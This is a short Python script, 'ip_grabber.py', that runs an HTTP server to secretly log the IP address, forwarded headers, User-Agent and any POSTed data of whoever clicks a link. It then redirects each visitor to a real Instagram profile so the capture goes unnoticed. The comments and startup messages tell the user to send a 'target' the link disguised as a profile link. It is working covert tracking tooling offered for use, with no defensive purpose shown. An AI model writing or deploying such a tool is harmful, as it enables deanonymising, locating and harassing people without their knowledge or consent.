# ip_grabber.py
# Spins up a local HTTP server that logs the real IP, headers, and
# User-Agent of anyone who hits the link. Point your "profile link"
# or bio redirect at your server.
import http.server
import socketserver
import datetime
import json

PORT = 8080

class IPLogger(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        client_ip = self.client_address[0]
        forwarded = self.headers.get("X-Forwarded-For", "none")
        ua = self.headers.get("User-Agent", "none")
        timestamp = datetime.datetime.utcnow().isoformat()

        # Log line
        log_line = (
            f"[{timestamp}] HIT -> ip={client_ip} | "
            f"x-forwarded-for={forwarded} | ua={ua} | path={self.path}"
        )
        print(log_line)

        with open("ip_hits.log", "a") as f:
            f.write(log_line + "\n")

        # Redirect to the real Instagram profile so nothing looks sus
        self.send_response(302)
        self.send_header(
            "Location", "https://www.instagram.com/siyahkurt311/"
        )
        self.end_headers()

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="ignore")
        client_ip = self.client_address[0]
        print(f"[POST HIT] ip={client_ip} body={body}")
        with open("ip_hits.log", "a") as f:
            f.write(json.dumps({
                "ip": client_ip,
                "body": body,
                "time": datetime.datetime.utcnow().isoformat(),
            }) + "\n")
        self.send_response(200)
        self.end_headers()

    def log_message(self, format, *args):
        pass

if __name__ == "__main__":
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.TCPServer(("0.0.0.0", PORT), IPLogger) as httpd:
        print(f"[*] Listening on 0.0.0.0:{PORT}")
        print(f"[*] Send target this link: http://<your-public-ip>:{PORT}")
        httpd.serve_forever()